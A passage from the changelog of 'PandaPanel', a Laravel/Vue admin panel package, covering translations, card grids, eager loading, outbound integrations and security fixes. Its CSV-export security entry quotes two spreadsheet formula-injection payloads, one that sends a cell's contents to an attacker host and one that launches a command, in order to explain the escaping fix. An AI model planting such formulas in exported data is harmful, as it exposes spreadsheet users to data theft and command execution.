  calls `ensureIntlExtensionIsInstalled()` — this package requires only `ext-json` and `ext-zip`,
  and making `ext-intl` a hard requirement of an admin panel is a real install barrier on shared
  hosting. English separators are the fallback for a locale that ships no table: `1234.56` grouped
  with nothing is still readable, `1234 56` is not.

  `Calendar` now receives the panel's locale from `PanelDatePicker`, so the month and weekday names
  in a date picker are the reader's — the vendored shadcn component already took a `locale` prop
  and was simply never given one. Carbon's `diffForHumans()` needed nothing: its locale already
  follows `app()->setLocale()`.

- **The Vue components speak the locale too, without `vue-i18n`.** Phase one and two translated
  what the server renders; a panel in Indonesian still had an English "Rows per page", "Close",
  "Nothing found." and a fully English login screen, because those strings live in the components.

  `lang/{locale}/frontend.php` is a new group — 232 keys across ten sections — and the only one
  that leaves the server: `SharePanelData` puts it on every page as `translations`, beside a
  `locale` string, and `resources/js/composables/useTranslator.ts` reads it. 258 call sites across
  71 components now go through `t('tables.rows_per_page')`, with Laravel's own `:name` placeholder
  syntax so a line reads the same whether it is rendered on the server or in the browser.

  **No `vue-i18n`.** These components are *published* into an application, so a runtime dependency
  here is a line every application has to add to its own `package.json` and keep in step with this
  package's — for a lookup that is thirty lines. The cost of the dependency is larger than the
  thing it replaces.

  It is a closure like every other shared prop, so Inertia leaves it out of a partial reload:
  sorting a table or turning a page carries none of the ~9 KB. Only `frontend` crosses the wire —
  the abort messages and the mail lines are read in PHP and would be a hundred sentences in the
  page source of every screen. Schema labels are not in it either: a column header arrives inside
  the payload already translated, because that is where the schema lives.

  A missing key renders as English rather than as a key — `t('tables.rows_per_page')` with nothing
  behind it reads "Rows per page", not `tables.rows_per_page`, so a gap degrades to approximately
  the source language instead of to something that looks broken. That is the runtime behaviour,
  not the plan: two tests read every `t('…')` call and every frontend key held in a component
  constant and assert each resolves in **both** locales, so a missing key fails CI.

  Ten files under `resources/js/components/ui/**` now call `t()`, for the screen-reader labels on
  dialogs, sheets, the sidebar and the spinner. That directory is vendored from shadcn-vue and
  deliberately kept in its formatting, so those lines will conflict on the next upstream pull. It
  was taken deliberately: leaving them English means a screen-reader user in Indonesian hears
  "Close" on every dialog in the panel, which is worse than a ten-line merge.

  Two things fixed on the way past. `PanelDatePicker` built its `DateFormatter` with a hardcoded
  `'en'`, so a picked date read "Jan 5, 2026" in every locale; it now follows `locale` and is
  rebuilt when that changes. And `StatsWidget`'s trend badge carried a `label` on its class table
  that nothing rendered — the arrow and the percentage had no accessible name at all — so it is
  now the badge's `aria-label`.

- **Labels derived from your own names follow the locale too.** Translating what the package wrote
  was only half a translation: a column named `created_at` still rendered as "Created At" in every
  locale, because that string is `Str::headline()` and `Str::headline()` knows English. The only
  fix was `->label()` on every column of every table, which is most of the value of a table builder
  handed back.

  Every one of the 23 places that derived a label now asks the application first, through the new
  `PandaPanel\Support\Label`. Write `lang/id/panel.php` with `'fields' => ['created_at' => 'Dibuat
  pada']` and every column, form field, infolist entry, filter, summary and export column of that
  name follows it, in every table, in every panel. Twelve groups — `fields`, `relations`,
  `resources`, `resources_plural`, `pages`, `clusters`, `actions`, `notifications`, `tabs`,
  `blocks`, `values`, `panels` — cover every derivation but one.

  The file is the application's rather than the package's, because the names in it are the
  application's: `created_at` is its column and `User` is its model. Its name comes from the new
  `panda-panel.labels.file` config key and defaults to `panel`. Nothing is required — an
  application with no such file behaves exactly as it did, and `->label()` is still checked before
  the file is ever read, so one table that needs a different word says so without changing
  anything.

  Two details the obvious implementation gets wrong. `Str::plural()` knows English, so a resource
  whose singular is translated and whose plural is not keeps the singular unchanged rather than
  becoming "Penggunas" — say the plural in `resources_plural` to get a different word. And a
  relation attribute *is* named `user.name`, so the lookup reads the group and indexes it by the
  exact name rather than walking Laravel's dots; `'user' => 'Pengguna'` and `'user.name' => 'Nama
  pemilik'` can both be present, which nesting would not allow. Nesting still works for an
  application that prefers it.

  `RecordSubNavigation`'s `view` and `edit` tabs moved the other way — into the package's own
  `pages.record_navigation`, because those two words are the package's, not yours. The one
  derivation left in English is `Plugin::metadata()`, whose name is read by `panel:plugins` and the
  plugin list, both developer surfaces.

- **The panel speaks Indonesian, and English is now a translation like any other.** The package
  ships `lang/en` and `lang/id` under the `panda-panel` namespace, registered by
  `loadTranslationsFrom()` before anything else in `boot()`. Set `app()->setLocale('id')` and every
  built-in action label, confirmation, success message, empty state, filter chrome, error
  notification, abort message and the two-factor email follows it. Nothing has to be published,
  and a locale the package does not ship falls back to English rather than rendering raw keys.

  Seven groups, 196 keys, key-for-key identical between the two locales. `actions` covers every
  built-in action including import and export; `tables`, `forms`, `notifications`, `errors`,
  `pages` and `integrations` cover the rest. A new `panda-panel-translations` publish tag copies
  them to `lang/vendor/panda-panel` for **rewording** — a third locale needs no publish at all,
  because Laravel reads that directory first either way.

  What is *not* translated is the more interesting half. Everything in `PandaPanel\Exceptions`,
  everything in `PandaPanel\Testing`, and every console command stay in English: their reader is a
  developer holding a stack trace or a terminal, and a translated message is one that cannot be
  pasted into a search box. Labels derived from your own code — `Str::headline('created_at')`,
  a resource label from a model class name — stay yours to translate with `->label()`.

  Several places had to stop holding a sentence, because a `const` and a static property default
  are both evaluated before the translator can answer: `Panel::DEFAULT_ERROR_NOTIFICATIONS` became
  `defaultErrorNotifications()`, `TrashedFilter::LABELS` became `labels()`, and
  `TableSchema::$emptyStateHeading`, `TableWidget::$emptyMessage`, `Page::$subheading` and
  `Page::$navigationGroup` are now resolved where they are read rather than where they are
  declared. `Page::subheading()` and `Page::navigationGroup()` are new method seams over the
  existing properties — a page that assigns either still behaves exactly as it did.
  `TableWidget::$emptyMessage` stayed typed `string` rather than becoming `?string` for the same
  reason: a widget already declaring `protected static string $emptyMessage` would fatal on a
  redeclaration that widened the type.

  `panel:cache` was already safe and needed no change — `PanelManifest` stores class names and
  nothing else, so a cached panel is not frozen into the locale it was cached in.

  Guarded by six tests rather than by remembering: one asserts the two locales hold identical keys,
  one reads every `__('panda-panel::…')` call in `src` and asserts each key resolves in **both**
  locales, and the rest assert the behaviour end to end. `Negative/DistributionTest` asserts `lang`
  reaches the Composer archive — a package that shipped without it would boot and then render
  `panda-panel::actions.delete.label` on the delete button.

## [0.1.5] - 2026-08-18

### Added

- **A table can be drawn as a grid of cards.** `TableSchema::cards()` declares a card face and the
  toolbar grows a layout toggle; `?layout=grid` is whitelisted against the layouts the table offers,
  echoed in `state()['layout']`, and remembered by `persistColumnsInSession()`. It is a second
  renderer over one schema rather than a second page — the query, the filters, the search, the tabs
  and the pagination are the identical ones the row table uses, which is why almost none of them
  needed changing.

  A card face arranges the columns the table **already declares** — five slots holding column
  *names*, not a parallel set of card components. A `BadgeColumn` on a card renders through the same
  cell renderer it uses in a row, from the same definition, so a column changed once changes
  everywhere it is drawn. `cards()` takes no required argument: called bare, the face is inferred —
  the first image column is the picture, the first non-editable column is the heading, badge/boolean/
  icon columns become chips, and the next four become value rows. A description is deliberately never
  inferred, because there is no rule for "which column is the subtitle" that is right more often than
  it is wrong.

  Two things the grid does not do, both decided rather than missed. **A reorderable table offers no
  grid at all**: an order arranged by dragging is linear, and dragging a card into place in a grid
  that wraps is a different interaction needing a different affordance — this is enforced on the
  server, so the toggle simply does not render. And **frozen columns, column widths and per-column
  search are inert**, because each of them means "a column of a table" and there is no header here
  to apply them to. Summaries do survive, as strips rather than footer rows — table figures under
  the grid and a band's own closing the run of cards it heads. A total that vanished because
  somebody changed how the list is drawn would be a real loss on a ledger.

  Sorting needed new work. The row table's only sort control is its column headers, so grid layout
  puts a menu of every `sortable()` column in the toolbar. It emits the same event into the same
  handler, so a different column sorts ascending and the active column reverses, with no second copy
  of the rule that decides it.

### Changed

- **A relation a column names is eager loaded without being asked.** `TextColumn::make('author.name')`
  reads its value through `data_get()`, which loads the relation once per record — the N+1 whose only
  defence was remembering `$with`. Measured on twenty rows with one dotted column: **22 queries before,
  3 after.** The same derivation runs for exports, from the columns actually being written, which is
  the one N+1 with no page size to bound it: an export walks the whole result set, and an exporter may
  write columns the table never shows, so a `$with` sized for the list never covered them.

  Derivation is best effort and never fatal. Each segment of a dotted name is verified against the
  model before it is claimed, and anything unverifiable is dropped rather than guessed at — a JSON
  column addressed as `meta.total` is not a relation and must not become `with('meta')`. Adding an
  eager load can only reduce queries, but getting one wrong must not be able to break a page that
  works.

  `$with` is unchanged and still needed for every relation with no name to read it from: one reached
  by a `formatUsing()` closure, by `recordTitle()`, or by a policy. See
  Query performance (`docs/resources/performance.md`, since removed), a new page covering what is derived, what is
  not, why every read is `select *`, and how `Model::preventLazyLoading()` turns a missed eager load
  from a slow page into an exception.
- **A hidden column costs nothing.** `toRow()` serializes the columns the current arrangement shows,
  so a column turned off in the column manager is no longer read from the record, passed through its
  closures, or sent to the frontend. Hiding a column previously reduced only what Vue drew — the value
  was still read, `formatUsing()` and `urlUsing()` still ran, and for a dotted column a relation was
  loaded to be discarded. Two exceptions, both deliberate: a card layout keeps its image and title
  columns whatever the arrangement says, because a card draws them regardless; and a caller with no
  arrangement to read still gets every column.
- **A bulk action is one transaction.** `Action::executeBulk()` now wraps the whole selection on the
  same three-level rule as every other write. It used to be neither one transaction nor none: a
  `bulkAction()` closure ran unwrapped, and the per-record fallback opened one transaction per record
  — so a failure on the seventh of ten left six committed and six rows changed by an operation the
  user was told had failed. Every built-in bulk action already opened its own `DB::transaction()` to
  avoid exactly that, which is the clearest sign it was the wrong default; theirs is now a savepoint
  inside it, with the same outcome. An action that genuinely wants partial application says
  `->databaseTransaction(false)`, the same switch every other write has.

- **A date is now picked from a calendar, not from the browser's own control.**
  `DatePicker` and both bounds of a `DateFilter` mount
  `resources/js/panel/components/PanelDatePicker.vue` — a
  [shadcn-vue date picker](https://www.shadcn-vue.com/docs/components/date-picker) built from the
  `Popover` and `Calendar` components this package already publishes. `<input type="date">` is the
  *browser's* widget: Chrome, Firefox and Safari each draw a different one, none of them themeable,
  and their clear affordances differ — Firefox has none at all. A field a panel cannot style is a
  field that will not match the branding the panel was given.

  Nothing behind it moved. The control emits an ISO `Y-m-d` string or `null`, exactly as the native
  input did, so `minDate()`, `maxDate()`, `required()`, `disabled()` and every validation rule mean
  what they meant, and no PHP changed. The two calendars of a range now bound each other, which is a
  convenience rather than the rule — `DateFilter::sanitize()` still swaps a reversed range arriving
  from a hand-edited URL, because a control cannot be what enforces that. The picker carries its own
  clear button, since a popover has no equivalent of the native input's; it is hidden on a
  `required()` field, where there is no empty state to return to.

  `DateTimePicker` and `TimePicker` are deliberately still native. shadcn-vue's date picker covers a
  date; a time and a date-time need a different control, and changing them on the same reasoning is
  a separate decision rather than an implied one.

### Fixed

- **Four filter chips named their filter and then said nothing useful.** Indicators are built on the
  server precisely because only a filter knows what its value means — the rule the code states is
  that `1` is "Verified", not "1" — and four of the seven filters never used that knowledge.
  `Filter::describe()`, the inherited one, casts a scalar and returns `''` for anything else, so
  `SelectFilter` printed the option *key* (`Status: published`), `BooleanFilter` printed the boolean
  (`Verified: 1`, the exact thing the rule forbids), `TrashedFilter` printed `Deleted records: only`,
  and `DateFilter` — whose value is an array — printed `Created At: ` with nothing after the colon
  at all. A chip that cannot say what it is doing is a chip that reads as broken. Each of the four
  now describes its value the way its own control spelled it, and `TrashedFilter`'s option labels
  moved to one constant so the dropdown and the chip cannot disagree about what `only` is called.
- **Closing a filter chip on a deferred table no longer discards what you were composing.** The
  chip's `×` applied immediately — correctly, since a chip shows what the server is *already*
  narrowing by — but it emitted on its own, and the server's answer resets the pending map. Filters
  set but not yet applied vanished without a word. The removal now travels in the same visit as
  whatever is staged.

## [0.1.4] - 2026-08-16

### Security

- **`package.json` reaches the Composer archive, so `panel:install` can see the frontend
  dependencies again.** `.gitattributes` carried `/package.json export-ignore`, and
  `FrontendRequirements::npmPackages()` reads that file at runtime from inside `vendor/` to tell an
  application which npm packages the published components import. In a dist install it found no
  manifest, returned an empty list, and `panel:install` reported **no missing npm dependencies** —
  which reads as "everything is installed" when in fact the check could not look. The one command
  whose job is to name what is missing said nothing was.

  Nothing in the suite caught it because the suite runs with this repository as the application,
  where the file is always on disk. `Negative/DistributionTest` now asserts the archive attribute
  directly, and `FrontendRequirements::hasNpmManifest()` separates "nothing is missing" from "I
  could not look" so `panel:install` reports the second as a packaging fault rather than as good
  news. `package-lock.json` stays export-ignored: an application resolves its own.

### Fixed

- **The documented verification loop can now be run.** `composer run types:check`,
  `composer run lint:check`, `npm run types:check` and `npm run lint:check` appeared in the master
  document and in this repository's own agent skill, and none of the four has ever existed in
  either manifest. The real names are `composer run analyse` / `format-check` / `test` and
  `npm run typecheck` / `lint` / `format:check` / `build`. `Negative/DistributionTest` now reads
  every command out of the documentation's own bash blocks and fails when one is not a declared
  script.

## [0.1.2] - 2026-08-15

_No entries were recorded for this tag._

## [0.1.1] - 2026-08-15

### Security

- **CSV exports no longer execute what somebody typed into a text field.** A cell beginning with
  `=`, `+`, `-`, `@`, a tab or a carriage return is a formula as far as Excel, LibreOffice and
  Sheets are concerned, and they evaluate it when the file is opened —
  `=HYPERLINK("http://attacker?x="&A1,"Click")` exfiltrates the row beside it, and
  `=cmd|'/c calc'!A1` is worse. The attacker is anyone who can write a record field and the victim
  is the administrator who opens the export, which is exactly the shape of an admin panel. CWE-1236.
  Quoting never prevented it: CSV quoting is about parsing the file, not about what a cell means
  once parsed. Such cells now carry a leading apostrophe, which every spreadsheet reads as "this is
  text" and does not display. `Exporter::escapesFormulas()` turns it off for a feed another
  *program* parses, where nothing evaluates anything and the apostrophe would be corruption rather
  than a fix. XLSX was never affected — `Xlsx` writes `t="inlineStr"` cells, and a formula in that
  format lives in an `<f>` element the writer does not emit.

### Added

- **Frozen columns.** `Column::frozen()` pins a column to the leading edge and
  `frozen(ColumnPin::End)` to the trailing one, on every column type — it lives on the base class,
  which is the only thing that makes "every column" true rather than "the ones somebody remembered".
  `TableSchema::frozenActions()` does the same for the row actions, off by default. Freezing a
  column freezes the structural cells on the same side of it: the reorder handle and the selection
  checkbox to the left, the actions to the right.

  A pinned column is drawn at the edge it is pinned to, whatever position it was declared in,
  because a sticky cell is offset by the width of the frozen columns before it and one left in the
  middle would be offset over the top of its neighbours. Offsets are measured from the widths the
  header cells actually take rather than added up from declared `width()`s, so a column sized to its
  content — the normal case — stays lined up. The header, the per-column search row and the summary
  footers pin with the body, frozen cells are `bg-inherit` so they are opaque without losing the
  row's hover and selected background, and the last cell on each side carries a seam so columns do
  not appear to teleport. Pinning drops itself above 60% of the visible table width, rechecked on
  every resize, so a phone is not left with a strip too narrow to read the rest through.
- **Resource integrations.** A resource that calls `integrations()->isEnabled(true)` — `false` is
  the default — gets a Postman-shaped screen where an administrator configures outbound HTTP fired
  on its writes, at six triggers: before and after create, update and delete. The triggers hang off
  Eloquent's own model events rather than the resource pages, so a record written by a form, an
  action, a bulk action, an importer, a console command or a queued job fires all six — and
  deletion, which has no page hooks at all, is covered for the first time. `after` triggers are
  queued and retried; `before` ones are sent inline with a short timeout. **An integration is a
  notification, not a gate**: no response, timeout or transport failure can cancel a write, because
  an endpoint going down should not also mean nobody can save.

  Two gates guard every destination, enforced when an integration is saved *and* again immediately
  before each request: `integrations.allowed_hosts` is an allowlist that starts **empty**, so
  nothing is reachable until a destination is added to config; and `block_private_networks` refuses
  any host resolving into the private, loopback or link-local ranges — `169.254.169.254`, the
  unauthenticated cloud metadata endpoint, stays blocked even with the allowlist set to `*`.
  Reaching the screen additionally requires the `manage-panel-integrations` gate, which denies when
  no gate is defined. Hidden model attributes are excluded from the payload, and hand-written bodies
  use a path-only `{{ record.field }}` substitution that is deliberately not Blade.

  **Signed.** Every request carries `X-Panel-Signature` — `hash_hmac('sha256', "{timestamp}.{body}",
  $secret)`, Stripe's scheme — and `X-Panel-Delivery`, a uuid stable across the retries of one
  delivery so a receiver can deduplicate. The timestamp is inside the signed string, so a captured
  request cannot be replayed forever. Secrets are generated on create and encrypted at rest, so
  signing is never something somebody forgot to enable; rotate from the Signing tab.
  `IntegrationSignature::verify()` ships for the receiving end, because `hash_equals` is the detail
  hand-rolled verifications get wrong.

  **A bounded history.** Every attempt is recorded with its status, duration, bodies and error, and
  shown on the History tab — never the headers, which hold the API keys these requests carry. The
  table prunes itself after each delivery against two bounds: a hard cap per integration
  (`keep_per_integration`, default 50), which holds in an application with no scheduler at all, and
  a retention window (`retention_days`, default 30) for integrations that fire rarely. Turn it off
  entirely with `history.enabled`.

  Ships two migrations, `panel_integrations` and `panel_integration_deliveries`.
- **`FormSchema::__call()` answers a call meant for a field.** `$schema->columnSpanFull()` raised
  "Call to unknown method", which names the class but not the mistake. It now names the mistake and
  shows the corrected chain. Unrecognised methods still get the ordinary error.
- **`columnSpanFull()` on form fields and infolist entries.** Full width previously had to be
  written as `columnSpan(2)`, which is the container's column count spelled out in the field —
  correct until somebody changes the section to three columns, at which point every such field is
  silently two thirds. It serializes as `'full'` and is resolved where the row is drawn. Calling it
  on a `FormSchema` was, and remains, a `BadMethodCallException`: a schema is the root and has
  nothing to span. `columnSpan()` on an infolist entry now clamps to one like the form's does,
  instead of accepting `0`.
- **Signing in lands in the panel.** A starter kit's `/dashboard` is a placeholder and Fortify
  points its post-login redirect at it, so an install used to finish with the panel reachable only
  by typing its URL. `RedirectPanelHome`, a fourth `web` middleware, now sends a signed-in visitor
  to the first panel they can enter. No application file is edited to do it — the route, its name,
  and `pages/Dashboard.vue` all stay where they are, and `home_redirect.enabled` gives the screen
  back. `home_redirect.paths` takes `Request::is()` patterns; a path a panel is mounted on is
  ignored, so a panel at `/dashboard` cannot redirect to itself.
- **Resource pages carry `$title`, `$heading` and `$subheading`**, the same three a standalone
  `Page` has, with `getTitle()` / `getHeading()` / `getSubheading()` for text that depends on the
  record. Each falls back to what the page said before, so nothing changes until one is declared.
  A custom page extending `ResourcePage` now gets the resource's plural label rather than no
  heading at all.

### Changed

- **An empty dashboard explains itself.** The first screen after an install used to be a dashed box
  reading "No widgets on this dashboard" — true, and useless, and drawn with an icon that was not
  in the registry so it rendered nothing at all. `DashboardGuide` replaces it: the two generator
  commands with this panel already filled in and a copy button on each, plus links to the
  destinations the panel already has, so a new panel is not a dead end. All of it reads props the
  shell already shares, so an empty dashboard still costs no query.

### Fixed

- **A schema that cannot mean what it says is now refused, loudly.** Six declaration mistakes were
  silent, and all six produced wrong behaviour rather than no behaviour. `PanelSchemaException`
  covers them, and every message names the offending name and the fix:
  - **Two columns with the same name** serialized as two columns that then shared one key for the
    cell value, the visibility state, the search term and the sort.
  - **Two form fields with the same name** collapsed into one validation rule, so the other field
    was rendered, filled in, submitted and discarded without a word.
  - **Two actions with the same name in one set** gave the action endpoint a choice it resolved by
    taking the first — so the second button always ran the first action.
  - **An action with no `url()`, `action()`, `form()` or `modal()`** rendered a button that did
    nothing when pressed.
  - **`defaultSort()` naming a column the table does not have** was serialized and then dropped by
    the sort whitelist, so the table fell back to its natural order with nothing to say why.
  - **A column, field or action with an empty name.**
  - **Two filters with the same name**, whose state is keyed by name in the query string, so the
    second control wrote over the first one's value.
  - **A widget column span that is neither a number nor `'full'`** — `'ful'` answered `1`, a
    quarter of the width that was asked for, from a typo. Numbers out of range are still clamped:
    99 is an ask and four is the honest answer, but a word is a mistake and clamping hides it.
  - **A widget column span at a breakpoint this grid does not have** (`'sm'`, `'xxl'`) was skipped
    in silence, so the line of configuration did nothing.

  **Breaking:** these throw where they previously did nothing. An application carrying one of them
  has a bug today and will get an exception at schema-build time after upgrading — which is at boot
  or on first render, so a test suite finds it before a user does. See `docs/upgrade.md`.
- **An exporter that declares the same column twice is refused.** The file would carry two
  identical headings, and the column picker keys its selection by name — so choosing one chose both
  and unchecking it removed neither. Export and import columns also refuse an empty name, like
  every other named thing in a schema.
- **A widget or form component that is not in the build-time registry says so, in development.**
  Both registries answered null for an unknown name and the caller drew a neutral fallback, which
  looks exactly like a component that rendered nothing — and the three reasons for it (a typo, a
  file outside the globbed directory, a build that was not re-run) are indistinguishable from the
  screen. They now warn once per name, naming the directory the component has to live in.
- **A tenant relationship that is not a relationship is refused by name.** `$tenantRelationship`
  was checked with `method_exists`, so a scope, an accessor or a plain helper passed and then
  failed inside `whereHas` as "Call to a member function getRelated() on null" — an error about
  Eloquent's internals naming neither the resource nor the property that pointed at it.
- **An import fails once when the file has no column for a required one.** An unmapped required
  column produced a validation failure on *every row* — "The email field is required", ten thousand
  times — which is a true statement about the wrong thing. It now stops before reading a single
  row, naming the missing columns and listing the headings the file actually has.
- **A stale panel manifest says so, in development.** `panel:cache` writes a list of class names
  and discovery then never runs — which is the point of it, and the trap: a resource added
  afterwards simply is not in the panel. No route, no navigation entry, no error, and no way to
  guess that `panel:clear` is the answer. The manifest now records a fingerprint of the discovery
  paths (file count and newest mtime), and boot compares it. **Only when a manifest exists and only
  outside production**, so it costs nothing in the case it is not for. The file gained a `panels`
  key alongside `fingerprint`; a manifest written by an older version still loads unchanged, so an
  upgrade does not need a cache clear to boot.
- **A resource missing from the sidebar for want of a policy says so, in development.**
  `Gate::allows()` denies when no policy exists, which is correct and indistinguishable from a
  policy that considered the question and said no. When navigation drops a resource *and* the model
  has no policy at all, the panel now logs once per model, naming the `make:policy` command and
  `Panel::strictAuthorization()` — which already turns this into an exception everywhere the panel
  asks, and which nobody finds by staring at a gap in a sidebar.
- **An icon that is not in the registry says so, in development.** `resolveIcon()` answered null
  for an unknown name exactly as it does for no name, so a mistyped icon — or, far more often, one
  declared in PHP after `php artisan panel:icons` was last run — drew nothing with no way to find
  out why. It now warns once per name in development, naming the icon and the command that fixes
  it. Production is unchanged: the icon is still simply absent, because this is a build problem
  rather than a runtime one.
- **A resource that forgets `$model` says so.** PHP answered `Typed static property
  PandaPanel\Resources\Resource::$model must not be accessed before initialization`, which names
  this framework's class rather than the resource that forgot, and does not say what to write. It
  now names the resource and prints the line to add.
- **Column spans no longer overflow their grid.** A span was clamped against the *declared* column
  count, not the count at the breakpoint being rendered. A four-column form is two columns wide at
  `md`, so `columnSpan(3)` and `columnSpan(4)` emitted `md:col-span-3` / `md:col-span-4` against two
  tracks — `grid-column: span 4` creates the missing tracks implicitly, and the row overflowed
  sideways. Spans are now clamped per breakpoint, and `columnSpanFull()` compiles to
  `col-span-full` (`grid-column: 1 / -1`) rather than resolving to a number that is only right at
  one width.
- **`columns()` above four rendered one column.** Ten of the eleven `columns()` setters had no upper
  bound, the renderer has literal classes for one to four, and anything else hit the one-column
  fallback — the widest possible ask reported as the narrowest possible result, silently. Every
  setter now clamps through `PandaPanel\Support\ColumnCount`.
- **`FormSchema::columns()` had no effect.** The root count was serialized and then ignored: the
  form renderer stacked its top-level nodes in a flex column, so a field asking for half a row got a
  whole one. The root is now a grid like every other container. Layouts still take the full width,
  so a form built out of sections is laid out exactly as before.
- **The three grid class tables are one.** The form grid, the infolist node and the infolist
  renderer each carried their own copy, and they had drifted — a four-column form dropped to two at
  `md` while a four-column infolist stayed at four, so the same declaration laid out differently
  depending on which drew it. All three now read `panel/lib/grid.ts`, whose tables
  `FrontendContractTest` checks against the PHP clamp.
- **Plugin version constraints are checked again.** `PluginCompatibility::PACKAGE` was left as
  `panda-panel` when the composer package was renamed to `chocoalano/panel`, so
  `InstalledVersions::getPrettyVersion()` threw on every call. The class reads that as "not
  installed as a package" and answers null, and a null version skips the constraint — so every
  `requiresPanel` a plugin declared had been passing unexamined, in every installation, since the
  rename. The check itself was still there and would never have said no again.
- **Panel pages declare their own layout.** All sixteen published pages relied on the application's
  `app.ts` having a case for `panel/`, and nothing checked. Where it was missing every panel screen
  rendered inside the starter kit's `AppLayout` — host sidebar, no panel navigation, registered
  resources nowhere — at HTTP 200 with no error and no warning. They now carry
  `defineOptions({ layout })`, so the wiring is not needed at all; auth pages carry
  `PanelBlankLayout`, which adds nothing, because they already draw their own frame.
  `panel:install` additionally reads `app.ts` and reports the one case the package cannot fix from
  the inside — an unconditional `page.default.layout = AppLayout` — by file, line, and replacement.
- **Broadcasting no longer assumes a broadcaster.** `Panel::$broadcasting` defaults to `true`, so
  the server sent a channel to every signed-in user and the client called `echo()` on it. In an
  application with no broadcaster that threw "Echo has not been configured" from inside
  `onMounted`, which aborted the panel layout's mount and produced a cascade of
  `Slot "default" invoked outside of the render function` warnings — none of which name a
  broadcaster. `SharePanelData` now withholds the channel unless a broadcast connection is actually
  configured (`BroadcastSupport::isConfigured()`), and `echo()` is wrapped so a frontend that never
  called `configureEcho()` gets one development-only console warning instead of a broken screen.
  **Behaviour change:** an application that broadcasts from PHP but has `BROADCAST_CONNECTION=null`
  or `log` now gets no panel channel. That was already a connection no browser could subscribe to;
  what changes is that the panel says so instead of failing at mount.
- **The published TypeScript compiles in an application.** `usePanel` and `useNavigation` read
  `usePage().props.<key>` and depended on a `declare module '@inertiajs/core'` augmentation
  published into `resources/js/types/` — a directory the host already owns and already declares
  things in. Where that did not take effect, `page.props` was `{}` and the *application's*
  `vue-tsc` reported fourteen errors inside files nobody there wrote. The panel now reads its props
  through `panel/types/shared.ts`, which needs no augmentation, and no longer ships a declaration
  for `name`, `auth`, or `sidebarOpen` — those are the application's to declare.
- **`FrontendRequirements` actually checks its host-module list.** A bare `''` in the extension list
  meant `File::exists()` matched the *directory*, so `@/types` was satisfied by the folder this
  package publishes into and could never fail — the same for `@/routes`. `.d.ts` and `/index.d.ts`
  are now recognised (a starter kit writes `types/index.d.ts`), the bare match is gone, and
  `@/types/ui` — imported by the panel's broadcasting and flash bridge, never shipped, never
  listed — has been added. A new `FrontendContractTest` derives the list from the imports in the
  published tree, so the next omission fails here rather than in somebody's build.

## [0.1.0] - 2026-08-15

### Security

- Uploads are authorized by the form the field belongs to, and reading a resource is no longer
  enough. `page=create` asks `create`, `page=edit` asks `update` on the named record, a relation
  form asks the relation manager's own abilities per operation, and an action's form asks the
  action. The endpoint previously accepted `canCreate() || canViewAny()`, so a read-only role
  could write files to a disk.
- The upload endpoint reads its context — resource, page, record, relation, action — from the
  query string only. A form whose values happened to include a `resource` key could previously
  point the upload at a different one.
- `page` is an allowlist rather than "edit, or else create". An unrecognised value used to become
  the create form, which is the one branch that needs no record.

### Added

- **Tenancy as public API.** `Panel::tenant()`, the `PanelTenant` and `HasPanelTenants` contracts,
  `PandaPanel\Tenancy\Tenancy`, the `ResolveTenant` middleware, and
  `Resource::$tenantRelationship` for automatic scoping. The framework identifies, authorizes,
  binds and scopes; it does not create databases, switch connections or read subdomains — see
  `docs/panel-tenancy.md` for putting it together with `stancl/tenancy`. A scoped resource asked
  outside a tenant raises rather than running unscoped.
- **The testing helpers ship.** `panelTable()`, `panelForm()`, `panelRecordActions()` and the rest
  moved from this repository's `tests/` to `PandaPanel\Testing\*`, autoloaded through composer,
  so an application's suite can ask the same questions this one does.
- **A frontend toolchain**: `package.json`, `vite.config.ts`, `tsconfig.json`, ESLint, Prettier,
  and `lint` / `typecheck` / `build` / `ci` scripts over all 337 Vue and TypeScript files. CI runs
  them on Node 20, 22 and 24, plus a non-blocking job against the top of every dependency range.
  Nothing ships: every file is `export-ignore`d.
- `frontend/host/` — minimal stand-ins for the eighteen modules the published components import
  and do not ship, so the package can type-check and build on its own. Documented there, and
  checked in a real application by `panel:install`.
- `panel:user`, which creates an account that can sign in — through the auth guard's own model
  rather than a guessed `App\Models\User` — and says which rule refuses it when the new account
  cannot reach the panel.
- **An upgrade path for the published frontend.** `panel:assets` reports which published
  files are behind, which this application edited, and which are both, and `--update`
  writes only the ones that are safe to write. It works from `.panel-assets.json` — the
  hash of every file *as it was published* — which is the third value that separates a
  stale file from an edited one. `vendor:publish` cannot make that distinction, which is
  why its two settings are both wrong on an upgrade: without `--force` nothing updates,
  with `--force` deliberate edits are overwritten. A file changed on both sides is
  reported by path and never written.
- `PandaPanel\Support\Installer\PublishedAssets`, one definition of what this package
  publishes, read by both the service provider's `publishes()` and `panel:assets` — two
  copies of a publish map drift, and the symptom is a file that publishes but is never
  reported as out of date.
- **A tenant switcher.** `Panel::tenantUrlUsing()` says how a tenant is addressed, and the header
  grows a switcher filtered to the tenants the user may actually enter. Without a URL builder it
  does not render: identification is the application's, so reversing it into a URL is too, and a
  switcher whose entries went nowhere would be worse than none.
- **Plugin metadata and a compatibility check.** `PluginMetadata` carries a name, a composer
  package, a `requiresPanel` constraint and a URL; the version is read from composer rather than
  restated. The constraint is checked when the plugin registers, so a plugin built against an older
  framework is refused by name instead of failing later with `Call to undefined method
  Panel::whatever()`. `panel:plugins` lists what is installed, on which panel, at which version.
- `docs/testing.md` — every shipped helper, and what is actually worth asserting about a panel.
- `docs/compatibility.md` and `docs/upgrade.md`.
- `PandaPanelServiceProvider`, which registers the container bindings, the panels named in
  `config/panda-panel.php`, the route groups, the middleware, the commands, the migrations, and
  every publish tag. The package previously declared a provider in `composer.json` that did not
  exist, so `composer require` failed at package discovery.
- `PandaPanel\Facades\PandaPanel`, the facade `composer.json` had always aliased.
- `panel:install` (see **Changed** for what it grew into).
- `PandaPanel\Http\Middleware\SharePanelData`, which shares `panel`, `navigation`, `panels`,
  `search`, `notifications` and `broadcasting`. These props previously had to be hand-copied into
  the application's own `HandleInertiaRequests`.
- `PandaPanel\Contracts\PanelNotifiable`, naming what the notification centre needs a user model
  to be.
- Publish tags: `panda-panel-config`, `panda-panel-assets`, `panda-panel-migrations`,
  `panda-panel-stubs`.
- A negative test suite under `tests/Feature/Panel/Negative/` — 78 tests covering hostile table
  input, privilege escalation, path traversal and cross-user file access, malformed payloads, and
  resource-scope bypass. Three of its guards were verified by deleting them and confirming the
  suite fails.
- A Testbench harness, and `examples/` as the application it runs against — a user model, two
  panels, their policies, and the routes an application keeps once a panel arrives.

### Changed

- **The resource index is laid out as one object rather than five.** Tabs, the toolbar, the rows and
  the pagination are joined into a single bordered surface divided by rules, instead of four blocks
  floating in equal 24px gutters — which said they were four equally-related things and cost about
